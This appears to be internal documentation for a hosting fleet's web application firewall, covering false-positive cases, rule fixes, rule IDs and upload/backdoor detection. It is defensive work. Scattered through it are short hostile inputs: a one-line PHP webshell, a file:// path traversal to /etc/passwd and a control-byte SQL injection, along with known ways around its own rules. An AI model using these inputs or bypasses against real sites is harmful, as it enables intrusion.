(The challenge on a whole site does not read the body: TBI's path is in `isChallengeExemptEndpoint`, `docs/challenge-arming.md`.)

Evidence: a 14-day read of rule 201's score-4 hits on all 8 edge nodes
(2026-12-04). Every JSON-to-named-host hit (69) was a webhook. The attacks at
that score were form posts (~620 no-UA comment spam), XML (xmlrpc, EWS
probes), and JSON to a bare-IP Host (~55 `/cgi-bin/webapi` router / camera
exploits). They keep firing and are pinned as negatives in the same test.

### FP case 9 — `WAF_RCE:PHP_OBJECT_INJECTION:BASE64` (329) on Joomla automated updates

**Shape:** `block` on `POST /index.php?jautoupdate=1`, UA
`Joomla.org Automated Updates Server`, from AWS. WAF_RCE is armed, so the
update server was nft-banned and pushed to the fleet blacklist for 7 days:
no Joomla site could auto-update.

**Why it tripped:** Joomla 5.4+ runs the extraction script through the front
controller (`index.php` requires `com_joomlaupdate/extract.php` when
`jautoupdate` is set). `extract.php` reads `password`, `instance`, `task`,
and `instance` is `base64(serialize(ZIPExtraction))`, a genuine object
marker. The Akeeba carve-out keyed on the admin-side `extract.php` path.

**Fix (in code), keyed on the payload, not the route.** A path key would open
329 for every Joomla request, and `?jautoupdate=1` is attacker-appendable
(WordPress ignores it). The exemption (cfm-edge's `modules/cfm_waf/src/objects.rs`) passes only when all
hold:
- `…/index.php` with a non-empty `jautoupdate` (last duplicate wins);
- every query/body parameter is one `extract.php` reads, each exactly once;
- `task` is `startExtract`, `stepExtract` or `finalizeUpdate`;
- `password` / `jautoupdate` carry no object/enum/reference marker, raw or in
  their full base64 decode;
- every object in the fully decoded `instance` is `ZIPExtraction` or
  `stdClass` (`extract.php`'s `allowed_classes`); any `E:` or `r:`/`R:`
  disqualifies, and every class is checked, not the first.

The decode matches PHP's: class names by their length prefix, canonical base64
only (nginx stops at the first `=`, PHP's non-strict decode carries on, so
`b64(clean)=b64(gadget)` would otherwise hide the gadget). Anything it cannot
vouch for falls through to the detector: a partly read body (Content-Length
≠ what was read), a non-form body, a repeated parameter, a key PHP rewrites
(NUL, leading space, `.`, `[`), a value that does not decode. Tests:
cfm-edge's `modules/cfm_waf/tests` (`requests.rs`, `fixtures/body_cfm.tsv`).

**Lesson:** when the legitimate request carries a real attack marker, key the
exemption on the full payload matching exactly what the consumer accepts.

### FP case 10 — `WAF_CMD_PARAM:CMD_CMD` (310) on WP File Manager

**Shape:** `challenge` on
`/wp-admin/admin-ajax.php?action=mk_file_folder_manager&_wpnonce=…&cmd=rm`
(and `cmd=mkdir`) from a site admin: every delete / new folder in the
plugin.

**Why it tripped:** wp-file-manager is elFinder, whose verbs `rm` / `mkdir` /
`ls` / `chmod` are shell command names. The elFinder carve-out knew only
Joomla's `task=connector`.

**Fix (in code):** the carve-out also accepts the plugin's admin-ajax action,
only on `…/wp-admin/admin-ajax.php` and only for a pristine single elFinder
verb. The query `action` is no routing proof (case 6), but none is needed: a
bare verb carries no payload on any handler, while a metacharacter, a path or
a non-verb still fires.

**Lesson:** a carve-out that only admits payload-free values does not need a
trustworthy routing key.

310 is a `block` since 2026-12-27 (ban held), so a verb that this carve-out does
not know is a 403, no longer a page to solve.

### FP case 11 — cPanel File Manager save / upload on `cpanel.X:443` (404 / 402 / 401)

**Shape:** a cPanel user on `cpanel.<domain>`. File Manager's **Save
Changes** (`POST /cpsess<N>/json-api/cpanel`, form-urlencoded, the PHP file as
the body) got 403 from 404 `WAF_PHP_WEBSHELL_BODY:RAW_EXEC`: `challenge_v2`,
turned into `block` for a cleared client by the engine (`after_high_risk`; a cleared client, high-risk
family). The editor reports it as "Your login session has expired", and
cPanel's `access_log` shows no save. `.php` uploads
(`/cpsess<N>/execute/Fileman/upload_files`) got 402 and 401. After a fresh
login the save got a `challenge_v2` 303, which an XHR cannot solve.

**Why it tripped, and the fixes (in code):**

1. *Detector.* `has_php_callable` read `$this->db->exec(` (PDO) as the global
   `exec()`: `<?php` (+2) plus exec (+3) hit the threshold of 5. No longer
   counted: `->name(` / `?->name(` with the arrow glued to the name
   (whitespace or a newline allowed before the arrow, the PSR-12 fluent
   chain), unless the `-` belongs to `--` (`$i-->system(` is
   `($i--) > system(…)`); `::name(` right after an operand; a one-line
   declaration `function name(` / `function &name(`. Still counted (fail
   closed): `$db -> exec(` (space after the arrow), a declaration split
   across lines, the global builtin, `@exec(`, `\exec(`. A whitespace-tolerant
   draft let a comment steer it (`<?php //->\nsystem($_GET[c]);` scored 4).
   The reason tag names only a call that scored (severity test 67b).
2. *Edge parity.* The panel listeners (2083/2087/2096) always passed cPanel's
   API / SSO / transfer endpoints through (`cfm_panel.lua` step 1,
   `cfm_panel_hosts.is_panel_api_or_sso`, the single copy of that list). The
   proxy subdomain on 80/443 ran the full WAF and vhost challenge on the same
   request. `cfm.lua` Step 0d now passes them to origin under three gates:
   - **host:** `cpanel.` / `whm.` / `webmail.` (not `mail.` / `webdisk.`) on
     a registrable domain: at least three labels, and exactly three only if
     the middle one is not a second-level name under a two-letter ccTLD. A
     prefix + public suffix (`webmail.gr`, `cpanel.com.gr`, `whm.co.uk`) is a
     tenant's own domain, whose vhost comes before cPanel's proxy vhost. The
     list is a heuristic (`SECOND_LEVEL_LABELS`), not the Public Suffix List.
   - **path:** only `/cpsess<N>/{json-api,execute,xml-api,login,websocket}/`
     (`is_session_api`, case-insensitive because the Go engine sees
     lowercased URIs), the subset of the ports' list that is cPanel's own UI.
     `/cpsess<digits>/` is cPanel's alone; the rest of the list (`/api/`,
     `/session`, `/execute/`, `/json-api/`) are ordinary app route names.
     Token API clients use `:2083`/`:2087`, where the full list applies.
   - **node:** `proxysubdomains=1` **and** `proxysubdomainsoverride=0` in
     `/var/cpanel/cpanel.config` (`proxy_hosts_reach_panel`; one worker reads
     it every 60 s into `cfm_decisions`; unreadable or absent = off). Only
     then does every such Host reach cpsrvd: the catch-all proxy vhost takes
     it and no tenant can own a real `webmail.x`. Elsewhere (DirectAdmin,
     proxy subdomains off, override on) Step 0d is off, and fix 1 still covers
     the PDO save.

   **Why the gates matter:** without them a spoofed `Host: cpanel.x` would
   walk past the WAF into a docroot. Step 0d runs after Step 0b (UA
   emergency), 0c (fingerprint `deny`) and the POST resume, and, like the
   panel ports, **skips the WAF, the challenge and Step 3** (traffic rules,
   the per-IP L7 decision). cpsrvd still authenticates every request; nft
   blocks, autoblock included, still apply. The decision engine mirrors all
   three gates (`panel_session_api.go`, in `engine.go` ingest after the access
   ring, so `edge_access_tail` still shows these requests), so File Manager
   traffic does not score its user as a scanner; the node gate matters there
   too, or a spoofed Host would hide a flood from the engine. Parity: the Go
   test reads the lists out of `cfm_panel_hosts.lua`, and both sides run
   `scripts/tests/fixtures/panel_session_api.txt`. `cfm_panel.lua` without the
   module passes nothing (fail closed, ERR at most once a minute); a worker
   with an older copy re-loads the file at most once a minute.
   Residual: a domain whose own vhost has a wildcard `*.example.com` alias
   ahead of the proxy vhost sends `cpanel.example.com` to its docroot.

**Lesson:** a pass-through keyed on Host must prove the Host reaches the
trusted backend, on this node, before it trusts the path.

### FP case 12 — `WAF_HEADER_VULN:HEADER_IF_WEBDAV` (603) on WebDAV sync clients

**Shape:** the Nextcloud desktop client deleting synced files:
`DELETE /remote.php/dav/files/<user>/<file>` with an RFC 4918 `If:` header.
603 read any `If:` as CVE-2017-7269 and pushed a `challenge_v2`; the delete
failed, and because the decision is per IP, every uncleared request from
that IP to any site on the node was challenged until 10 min after the last
retry. Over 150 h these were the **only** 603 hits on the fleet (16, no
attack).

**Why it tripped:** `If:` and `Lock-Token:` are ordinary WebDAV headers
(Nextcloud, ownCloud, Office, the Windows mini-redirector, Finder, davfs2).
The CVE is an IIS 6.0 overflow, and no node runs IIS.

**Fix:** the `If:` / `Lock-Token:` checks (`HEADER_IF_WEBDAV`,
`HEADER_LOCK_TOKEN`) were removed. A narrowed exploit-shape check was
rejected: written from memory, not the PoC, for a server we don't run. 603
keeps httpoxy (`Proxy:`) and CVE-2025-24813 (Tomcat partial
`PUT …/session` + `Content-Range`). Apache mod_dav's `If:` bug
(CVE-2006-20001) is fixed by an httpd update, not by blocking every WebDAV
client. Test: cfm-edge's `modules/cfm_waf/tests/heads.rs`.

**Lesson:** a header's mere presence is a signal only if no legitimate client
sends it, and a CVE rule must target software the fleet runs.

### FP case 13 — `WAF_CTRL_CHARS` (601) on Socket.IO long-polling

**Shape:** a browser sending `POST /socket.io/?EIO=4&transport=polling` with a
`text/plain` body. Engine.IO v4 joins the packets of one polling POST with
`0x1E`; 601 read any byte in `0x0E-0x1F` as a payload and pushed a
`challenge_v2`, which an XHR cannot solve. Rare (a client polls only before
upgrading to websocket, or when websocket is blocked), but every Socket.IO
app can send it.

**Fix:** `0x1E` left 601's **body** scan. It is framing beyond Socket.IO:
Engine.IO v4 under any mount path, ASP.NET SignalR's JSON protocol (handshake
over long-polling / SSE included), RFC 7464 json-seq. A carve-out keyed on
`/socket.io` + `EIO=4` + `transport=polling` was rejected in review: it
missed those and custom paths. The query leg keeps the full byte set (none
of these protocols put `0x1E` there); every other control byte still counts.
Test: cfm-edge's `modules/cfm_waf/tests/body.rs`.

**Decided: the query leg stays raw (no `%01` decoding).** Measured over the
8 edge nodes' access logs, 11-18 Nov, ~240 M requests: six queries carried an
encoded byte decoding would turn into a hit (`%01`-`%08`, `%0B`, `%0C`,
`%0E`-`%1F`), none an attack (GPTBot on a site's broken opensearch link; a
cPanel File Manager folder named with PNG header bytes). Decoding would add
challenges and catch nothing. The count misses request bodies and requests
nginx refuses itself (`access.bad_request.log`): re-measure before changing
it.

**Known limit:** Python's `str.split()` and Java's
`Character.isWhitespace()` treat `0x1C-0x1F` as whitespace, so
`union\x1eselect` in a body passes 301 and no longer trips 601. It matters
only to a Python / Java app tokenising that way; MySQL, PostgreSQL and the
shell do not, and `0x1C`, `0x1D`, `0x1F` still trip 601.

The rest of 601 in the same week (56 hits): 8 were the Optimization
Detective beacon under a language prefix (`/en/wp-json/…`, fixed), 47 came
from datacenter addresses (`Go-http-client` `POST /` with text bodies, Psiphon
`/inproxy-broker`). None was a visitor.

**Lesson:** a byte that is framing in a common protocol cannot be a payload
signal in a body; carve out the byte, not one app's path.

### FP case 14 — `WAF_UPLOAD_CONTENT` (402 / 415) on a plugin zip under `/wp/`, and a Jetpack zip

**Shape:** a plugin `.zip` uploaded from `plugin-install.php` to
`/wp/wp-admin/update.php?action=upload-plugin` (titan, a staging site, a
Greek ISP, four blocks on 2026-12-05/06, 415 `UPLOAD_PHP_TAG_DEEP:zip`).
WordPress there lives in its own directory (`siteurl` = `/wp`, home = `/`),
so the admin is `/wp/wp-admin/`. The installer is exempt from the body-PHP
rules (`is_known_legit_php_upload_endpoint`) only at the exact root path
`/wp-admin/update.php`.

**Remedy: a rule-scoped exclude** (applied 2026-12-19):
`cfm webtop waf exclude add /wp/wp-admin/update.php --type path --rule 415 --scope <host>`.
In six weeks of 402 / 415 hits on 8 nodes (2026-11-06..12-19) this was the
only plugin upload under a prefix that was blocked, and the access logs
(3-7 days) showed every plugin / theme upload at the root path, none under
a renamed admin path. 402 / 415 see `<?php` only in a zip entry STORED
without compression; most plugin zips are deflated and pass anyway.

**Rejected: exempting `*/wp-admin/update.php` (any prefix) in code.** Built
and dropped after two independent reviews (2026-12-19):
- a prefix can be a second app: a subdirectory with its own front
  controller (`/shop/.htaccess` -> `/shop/index.php`) answers
  `/shop/wp-admin/update.php` itself, with the upload rules off; at the root
  the real WordPress file always answers. That no other CMS has a
  `wp-admin` does not matter: the attacker picks the URL;
- narrowed to "every file part a `.zip`, read over the whole body", it still
  let through `s.php.zip` (Apache's `AddHandler` runs it), an app that names
  the stored file from another field, and, without cfm-edge's facts, any
  bytes named `.zip`.

**The general fix, not built yet** (`docs/ROADMAP.md` §1): exempt a
prefixed installer only when `<docroot>/<prefix>/wp-admin/update.php` exists
on disk. Apache then runs WordPress's own file, never another app's front
controller. The daemon knows the cPanel docroots; the edge asks only for a
POST with `action=upload-plugin|upload-theme`. It does not cover an admin
path renamed by a rewrite (Hide My WP style): the file is not at the URL's
path there.

**Not changed: a zip with PHP in it outside the installer.** The same six
weeks held two other zip uploads with PHP inside:
- an attack, earth 2026-12-16: a 215-byte zip as an icon-font upload through
  `admin-ajax.php`, from a hosting network (402 block);
- Jetpack, titan 2026-12-17: WordPress.com's media upload
  (`admin-ajax.php` with Jetpack's signed query, from Automattic's network)
  of a 67 KB zip into the media library (402 block, 403 only).

A zip carrying PHP is blocked on every path but the installer, whoever
sends it: the same upload through `async-upload.php` is blocked too, so
exempting Jetpack would give WordPress.com more than the site's own admin.
The edge cannot verify Jetpack's signature (it needs the site's token); a
carve-out keyed on Jetpack's networks (as for XML-RPC,
`is_known_legit_xmlrpc`) is possible, but was not taken for one upload in
six weeks. A site that needs it gets a rule-scoped exclude of 402.
cfm-edge's facts do not read archives (ClamAV does), so 402 / 415 are the
only edge rules that see a stored entry's `<?php`.

### FP case 15 — `WAF_SSRF` (701) on a scanner's stack trace, a pasted link and a phone number

**Shape:** the kept WAF logs of the 8 edge nodes (6–19 November and 13–27
December 2026) hold 401 hits of 701. By path, address and User-Agent (the log keeps no
body) 149 were attacks, 16 were bots, and 236 were ordinary use on 18 sites:
- `SSRF_FILE`, 166 hits: a cookie-consent plugin's scan service posts its report
  to the site's REST webhook. The report names the script that set each cookie,
  as a stack frame of the scanner's own code:
  `(file:///srv/app/x.js:10:5)`. A service cannot solve a challenge, so
  no report arrived;
- `SSRF_FILE`: a post saved with a link to a file on the author's own PC
  (`<a href="file:///C:/Users/…"`);
- `SSRF_DWORD_IP`: a page with `tel://2102345678`. A Greek landline has ten digits
  and is a number an IPv4 address can be.

**Fix:** 701's check (cfm-edge's `modules/cfm_waf/src/ssrf.rs`) takes
those three out and reads the rest again:
- a frame in brackets: `file:///`, a path of letters, digits and `_./-`, then
  `.js:<line>:<column>)`. It names no file a server could read;
- `<a … href="file:///<drive>:/Users/…`: a link of a post (an image still hits);
- a decimal number behind `tel://`. Behind any other scheme it is an address as before.

**A `C:` path is a file read on Linux too:** PHP's `file_get_contents` resolves `..` in
`file:///C:/Users/../../etc/passwd` before it looks for `/C:`. So:
- neither `file://` is let go when `../` or `..\` stands anywhere in the query or the
  body. The one report that was read (15 KB, 11 frames) has none;
- the link is let go only when nothing in the text is a known way to one for an app that
  works on it once more: a `%xx` left after two decodes, `\u`, `&#`,
  `&period;` and its like, a backslash before a letter or digit, a sign, a space, a tag or an odd byte between the dots, a
  `<base>` / `xml:base`. It is a list, not a proof. The link's own closing quote is not
  relied on (a decoded `%22` is part of the path to the app), nor is the tag: `<a ` can
  stand in another tag's attribute.

Each `file://` is judged by itself; after them the other schemes are read, then the numbers.

**What it leaves (still hits):** a frame that the body budget cuts in half, a frame in a
`.mjs` or `.ts` file or under an `@scope` folder, a `file:` address that is a field's
whole value or an image, a file under any other path, a post with such a link and an
`&#8217;`, a `C:\Users` in its text or a block editor's `\u002d`. The 34 hits of a tracking
plugin's events were not read, so they may still come.

**Native:** cfm-edge's engine takes the same three out since version 15 (`ssrf_address`,
701's rev 2 in `configs/cfm-waf.rules`), and alone: 701 has no Lua. An older engine leaves 701
out.

**Lesson:** a scheme in a text is not an address someone asks the server to
fetch. Ask what else writes it: a stack trace, an editor, a phone link.

### FP case 16 — `WAF_RCE:PHP_OBJECT_INJECTION` (333) on a WP All Import upload

**Shape:** a shop's admin uploads a product export to WP All Import and gets a
403, again and again: `POST /wp-admin/admin.php?page=pmxi-admin-settings&action=upload`,
`multipart/form-data`, with a login cookie. The export's cells hold WooCommerce /
plugin settings as PHP writes them (`O:8:"stdClass":…`), the text 329 and 333
look for.

**Fix:** the rule lets it go by itself (cfm-edge's `objects.rs`, `all_import`; CFM's Lua until 2026-12-30): an
object that stands inside an uploaded FILE of that one request:
- `/wp-admin/admin.php` at the root or one directory below, so that the path cannot
  be another application's route with that ending;
- one `page` and one `action`, read as PHP reads them;
- an object in the query, in a field or in a file's name still blocks.

329 (the same object with no login cookie) is unchanged: the plugin's page asks
for a login.

**Lesson:** a file that is data to the application may hold any text. The marker
matters in what the application unserializes, which is a field.

### FP case 17 — `WAF_XSS_BODY` (330) on editors CFM does not know

**Shape:** in its logonly burn-in, 330 hit HTML that a site's own staff save:
course pages, shop descriptions, page builders outside `/wp-admin/`. The gates for
a login CFM knows (WordPress, `Authorization`, the admin paths) do not cover every
CMS.

**What told them apart:** each of those requests came from a page of the same
site and said so in `Referer`. The attackers' had no `Referer`, or a search
engine's. One more kind was legitimate: a program that posts with a key of its own.

**Fix:** `det.xss_body_own_client`: a same-site `Referer` or `Origin`; neither of
them and `Sec-Fetch-Site` of the same site; a header that carries a key (a
signature, an API key, an `X-…-Token` that is not a CSRF token); `/xmlrpc.php`. With it
the rule went to `challenge_v2` (2026-12-27).

**What it leaves:** a `Referer` can be forged, and an attacker who does passes 330.
It was a logonly rule, so nothing is lost, and the rules for a query (302) and for
known exploits do not use this gate. A real visitor whose browser sends no
`Referer` solves the challenge and the edge sends the post again, unless it is
larger than `post_resume_max_len`: then it is lost.

**Lesson:** when the false positives are of a kind and the attacks are not, gate on
that; do not list sites.

### Structural anti-patterns to check during rule review

Every one of these surfaced as a real FP above. Read new detector PRs with
them in hand.

| Anti-pattern | What to check | Case |
|---|---|---|
| Plain-substring match on a common word fragment (`onerror`, `onload`, `eval`, `system`) | Anchor on `%f[%w]` or equivalent | XSS (#2) |
| Length-based rule on the URI path | Does a CMS template inject `data:` URIs, `srcset=` strings or unquoted `url(…)` a crawler follows? | LONG_PATH (#1) |
| Generic "this isn't UTF-8" validator | Does it fire only on bypass primitives (overlong / surrogate / out-of-range), or on all non-UTF-8? | BAD_UTF8 (#3) |
| Protocol-scheme scanner over args/body | Which schemes do top WP / Joomla / Magento plugins store as config, and which does ordinary text carry (a stack trace, a pasted link, `tel://`)? | SSRF_FTP (#4), SSRF_FILE / SSRF_DWORD_IP (#15) |
| Body-content scanner (code shapes, PHP openers, SQL keywords) | Which admin tooling writes this shape? Does the rule belong off `/wp-admin/`? | PHP_OPENER (#5) |
| Per-byte walker on body | Does it assume text? Multipart uploads carry arbitrary binary. | BAD_UTF8 (#3) |
| Rule that depends on buffer composition (e.g. `args + "&" + body`) | Tests pass complete, self-contained inputs, not rely on how the WAF concatenates args and body | BAD_UTF8 (#3) |

### Pre-merge checklist for a new detector

1. **Run on a captured production log.** Replay the rule against
   `cfm.waf.log` (or `access.log` if pre-WAF). Expect zero FPs at logonly
   over more than 24 h before promoting.
2. **Check `/wp-admin/` and `/wp-json/` traffic specifically.** Almost every
   FP above came through WP admin / REST. Carve out at the call site
   (cleanest) or with a per-vhost exclusion (operator-driven) rather than
   tightening the detector.
3. **Check bare-IP `host` traffic separately.** `WAF_IP_HOST` already catches
   it; another rule firing on the same requests double-challenges research
   scanners (Palo Alto Cortex Xpanse, Censys) at IP-only endpoints.
4. **Check Facebook + Instagram traffic.** AS32934 has its own crawler shapes
   (`facebookexternalhit`, in-app browser UAs), with URLs sometimes mangled by
   its link-preview infrastructure.
5. **For length / encoding / protocol-scheme rules, write the anti-pattern
   test first.** Take the most realistic legitimate input that could trip the
   rule (a multipart POST, a `data:` URI in the path, a `;base64,` body, a
   legacy ISO-8859-x form post) and assert it does not fire. Then the
   positive case.
6. **Start at `logonly`.** Promote only after `cfm webtop waf hit-rates`
   shows `ok_to_promote` (rate < 0.01%) over a representative window and the
   JSON log shows no host with a disproportionate hit count.

---

## Rule IDs

What each rule has hit, its false positives and what to do with it next
(promote, fix, delete): `docs/waf-rules-ledger.md`.

Every WAF rule has a stable numeric ID grouped by first digit:

| Group | Range | Family |
|---|---|---|
| 1xx | 100-199 | Path / traversal |
| 2xx | 200-299 | Client identity (UA) |
| 3xx | 300-399 | Injection (SQLi, XSS, RCE, b64, deserialization, XXE, shellshock, …) |
| 4xx | 400-499 | Upload / malware / obfuscation |
| 5xx | 500-599 | Auth abuse / brute force |
| 6xx | 600-699 | Header / protocol anomaly |
| 7xx | 700-799 | SSRF / external interaction |
| 8xx | 800-899 | Information disclosure / debug |
| 9xx | 900-999 | Reserved (future detectors) |

Stability rule: **never renumber** an existing ID. New rules get the next free slot in their semantic group. Drift between `configs/cfm-waf.rules` and the Go registry (`internal/webdetector/waf_rule_ids.go`) is caught by `TestWAFRuleIDs_AreTheRulesFiles`.

The assignments themselves are not copied here (a copy drifted: it showed
block rules as logonly and missed 439, 440 and the CVE band). List them with
`cfm webtop waf rules` (`--json` for scripts) or `GET /api/v1/waf/rules`.

### Where IDs surface

- **WAF log line** — `cfm.waf.log` events carry `waf_rule_id=N` alongside the existing `reason=` field.
- **History persistence** — stored in `HistoryEvent.Payload["waf_rule_id"]` for forensic queries.
- **Behind-the-headline rules (`also_rule_ids`, 2026-10-06)** — `cfm.waf.log` and the history payload also carry `also_rule_ids`: the OTHER rules that matched the same request behind the headline (`cfm_waf.also_rule_ids`, distinct, ascending, at most 16; record-only, nothing enforces on them). Without it a logonly rule placed after a stronger one never appears anywhere: a 30-day fleet read (2026-10-06) found **zero** hits for 421-425 and 430-436/439, which run after 402 (block) and 404/437/438 (challenge). `GET /api/v1/waf/engine/summary?rule=<numeric id>&also=1` also matches events where the id is in `also_rule_ids` and reports how many as `also_matches` (without `also=1` a numeric filter stays headline-only, which the cfm-admin WAF page relies on); the MCP `waf_rule_detail` shows the split as `web_by_id {total_events, headline, also_matches}`. **Sampled, not exact:** the list rides the ip_push, and the edge sends at most one push per (IP, reason family, tier — and rule, on the block tier) per `push_cooldown` (60 s), so a rule matching behind the headline on 100 requests from one IP in a minute counts once. Read `also_matches` as a presence signal (does the rule fire at all, on which hosts/IPs), not a rate; an exact per-rule edge counter (a shdict `cfm_shdict.incr` per matched id, exposed via the bridge) is the follow-up if a promotion decision ever needs volumes. Residual: a rule after a **block** that ends the list is still never evaluated on that request, so it cannot appear in `also_rule_ids` either (cost design, see the autoblock decision record). The panel edge does not push, so it is web-only.
- **API** — `GET /api/v1/waf/rules` returns the registry with group / group_name / reason_family / default_mode, and `description` (what the rule looks for, from `configs/cfm-waf.rules`; the operator's, a scoped caller gets the names alone). cfm-admin shows both next to a rule's number: in the WAF log, on the Exceptions page, and there as a list of all rules (tab "WAF rules").
- **Header lines** — the WAF reads up to `max_header_lines` (default 1000, never below 100) request header lines (`cfm_waf_util.waf_request_headers`); nginx forwards every line, so before 2026-10-09 a header past line 100 was invisible to the WAF. A request with more lines is logged as `[cfm] header_lines=over_max` (one line per IP a minute) and, under `max_header_lines_mode = "block"` (default `logonly` for burn-in), refused with `431` on the web edge / blocked as `WAF_HEADER_LINES` on the panel ports.
- **CLI** — `cfm webtop waf rules` prints the table grouped by family; `cfm webtop waf rules 701`, or a word, prints what it finds. `--json` for scripts.

The `rule_id` field returned by the bridge's `/nginx/decision` endpoint is a **separate** namespace (decision-engine traffic-rule IDs, not WAF rule IDs). The WAF path uses `waf_rule_id` everywhere to avoid collision.

---

### Rules removed

A rule that logs for months and never earns a promotion is removed, not kept.
Its id stays reserved and is never given to another rule: old history rows and
excludes still hold it. A line that a node's `[waf]` still has for
it is ignored.

| Removed | Rules | Why, and what still covers it |
|---|---|---|
| 2026-12-29 | 10035 (WP Rocket: a beacon the edge could not read whole), `logonly` | Every hit was a visitor's own browser. 10034 still refuses the exploit and a cut body that no browser sends |
| 2026-12-27 | 421 to 425 (`WAF_DROPPER`: a PHP dropper's exit markers, wget-then-curl, size probe, forged file time) and 430 (`.htaccess` / `.user.ini` handler lines), 432 (PHP in a body that starts as an image, a PDF or a ZIP), 433 (`eval` of a base64 literal), 435 (a function name joined from pieces), all `logonly` | Next to no hits on the 8 nodes. PHP in an uploaded file or as the body itself is blocked by 401, 402, 404, 415 and 416. Not seen any more: some of these shapes inside a JSON body |
| 2026-12-27 | 503 (`WAF_ADMIN_XSCREEN`: a request to a WordPress admin endpoint that did not come from its own screen), `logonly` | Nearly all its hits were real administrators; one did point at a break-in. An odd WordPress login is `account_takeover`'s to report now (`docs/account-takeover.md`). Nothing else sees a stored XSS that drives an administrator's own browser: a new administrator or plugin is the sign |
| 2026-12-27 | 610 (`WAF_RANGE_ABUSE`), `logonly`, and 611 (`WAF_BAD_UTF8`), `disabled` | 610 had no hit in the logs we keep, 611 only legitimate traffic (FP case 3) |

---

## Backdoor / obfuscation family (431-440)

Reason family **`WAF_BACKDOOR`**, in `_M.WAF_HIGH_RISK_REASONS`: a challenge
for a cleared client converts to block. The first set came from a captured
webshell (2026-05-19, `wp-content/themes/bridge/includes/radio.php`, a
char-pool-obfuscated PDF-polyglot loader). Each rule catches a different class
of evasion. Modes: 431, 434 and 436 `challenge_v2` (ban
held), 437 `challenge_v2`, 438 `block` (armed, 6 h ban), 440 `block` with its
ban held. Per-vhost exclusions apply as usual
(`cfm webtop waf exclude add /path --rule 431`).

### Rule 415 — `rule_upload_content_deep`

Family `WAF_UPLOAD_CONTENT`, **`block`** since 2026-11-24, its ban held per
rule (`HoldAutoblock`, `RULE_415 = 0`). 402's PHP / JSP openers (`<?php`, `<?=`
with a PHP expression after it, `<jsp:`) in uploaded **file** parts (a
`filename=`) past 402's 2 KB window: a webshell after 2 KB of image data, or
in a second file. Each part is read from its start, to the multipart budget
(16 KB). It also reads the `<?` short tag when code follows, which 402 does
not: 402 scans text fields too, and a ticket quoting `<? echo $title; ?>` is
no webshell. The tag names the file's extension (`UPLOAD_PHP_TAG_DEEP:<ext>`).

**Roundcube's attachment upload (2026-12-19).** In compressed data the short
tag with code-like bytes after it turns up by chance: a PDF attached in
Roundcube (qualityweb, 2026-12-18) was blocked three times. On Roundcube's
attachment upload only, a
file whose own first bytes say a binary format (PDF, JPEG, PNG, GIF, RIFF /
WebP, TIFF, ICO, ISO media, Office, RTF, MP3, FLAC, Ogg, Matroska) does not
count when its only match is the short tag; `<?php` always counts, and a text
file keeps the rule. Roundcube's upload is read where it can only be
Roundcube: a `cpanel.` / `whm.` / `webmail.` proxy host (as rule 302's cPanel
carve-out: on any other vhost a POST to `/cpsess1/…` boots that site's front
controller, whose plugins read `$_POST`), the **raw** path
`/cpsess<N>/3rdparty/roundcube/…` exactly, with no `%`, `//` or dot segment
(nginx's `$uri` decodes and merges them), and `_action=upload` as a whole
query parameter. There it is behind a cPanel session and attachments are
stored outside every docroot. Residual, as for 302: with
`proxysubdomainsoverride=1` a tenant's own `webmail.<domain>` site can be an
app.

**WordPress's media upload (2026-12-21).** The same waiver holds on
`/wp-admin/async-upload.php` (at the root or in a directory, the raw
path exactly, as for Roundcube) for a file under a media extension (images,
PDF, audio / video, legacy Office) whose own bytes say a binary format, sent
in the shape WordPress's uploader sends it: a `wordpress_logged_in_*` cookie,
a `_wpnonce` field and the file in the `async-upload` field. An admin on
beprincess.gr (mars) was refused a WebP product photo four times in five
minutes on 2026-12-16. WordPress refuses that endpoint without a login that
may upload files and keeps a file only under an allowed extension. Residual
(review 2026-12-21): the edge cannot tell that the vhost runs WordPress, or that the path is its own there. On a
site whose front controller takes every path and stores uploads without a
login, a sender who forges that shape and knows the test below gets a
short-tag file past 415; `<?php` still blocks. The shape keeps the waiver off
every request not aimed at it.

**WordPress's REST media routes (2026-12-30).** Since WordPress 7.1 the browser makes an image's small sizes and sends each
by itself, so one photo is many requests, to `/wp-json/wp/v2/media` and `/wp-json/wp/v2/media/<id>/sideload`; an
administrator's upload on earth was refused at one of them (2026-12-29), and the edge's answer to its address took the
rest of the photo along. The waiver holds there too: the same cookie, an `X-WP-Nonce` header, the file in the `file`
field, and no `rest_route` parameter in what the rule reads, named as PHP reads names (WordPress takes the route from that
before the path). WordPress's code asks for the `upload_files` right on both. The residual above is theirs too. Refused as before:
plain permalinks and `/index.php/wp-json/`, another REST prefix, a directory with other than letters, digits, `_` and `-`, a client without the
login cookie or with the nonce elsewhere, a type not in the list.

On all three of WordPress's addresses, since then: up to two directories in front (`async-upload.php` had one), and in what the rule reads
no file in any other field and no `rest_route`. So a plugin that adds a file of its own to WordPress's upload has no waiver any more.

**On all of them, the short tag must not look like a statement.** A `<?` in the file
opens one when, before the first non-text byte, the printable text after it
holds a `;` (or ends with `?>`) and a `(`, a backtick, `include` or
`require`. That test, and the file's first bytes, are the engine's (tag
`UPLOAD_PHP_TAG_CHANCE`: such a short tag, and no code in any other file). Which page it is, cfm-edge says: Roundcube's
(`judge.rs`) and WordPress's, with a media extension on every file (`files.rs`, `wordpress_media`, since
2026-12-30). Everywhere else it counts as code. Chance bytes do not: 4 GB of random bytes
behind a WebP header tripped the short-tag read in 40 parts (about one per
100 MB of uploads), and none had such a statement; the longest printable run
after the opener was 10 bytes. Every short-tag shell of the reviews below
does, so it still blocks on these pages, as does `<?php`, a text file or a
non-media name. A sender who knows the test can defeat it (a high byte in a
string before the call); that is why it waives only where the endpoint
itself needs a login, never elsewhere. More than 64 openers in a part count
(fail closed).

Everywhere else 415 is unchanged. Two wider waivers were
reviewed and dropped: one read from cfm-edge's body facts (their short-tag
check is narrower, `<?$a=$_COOKIE;…` glued, and a decoy file could vouch for
the shell through an extension the two sides compute differently), and one
keyed on the bytes holding no superglobal or shell call (a `<?=` shell built
from `getenv()` / `getallheaders()` avoids any such list, and the sender picks
the magic bytes). Another site with the same false hit on another endpoint gets a
rule-scoped exclude (`--type path --rule 415 --scope <host>`).

402 reads superglobal words only in file parts and only next to a PHP opener
in the same part (any `<?` but an XML-style PI PHP cannot parse:
`<?xml version=`, `<?xml-stylesheet`, `<?xpacket`, `<?mso-application` plus an
attribute; `<?xml:` is a goto label and counts; or `<script
language="php">`). So `$_POST` in a ticket or an attached `error.log` is no
402 FP; `<?php` / `<?=` alone still block anywhere in the window.

**Promotion (2026-11-24).** Logonly from 2026-10-09: these bytes were never
scanned before, and a text attachment quoting PHP would be a 6 h ban at block.
Two fleet reads before the promotion:
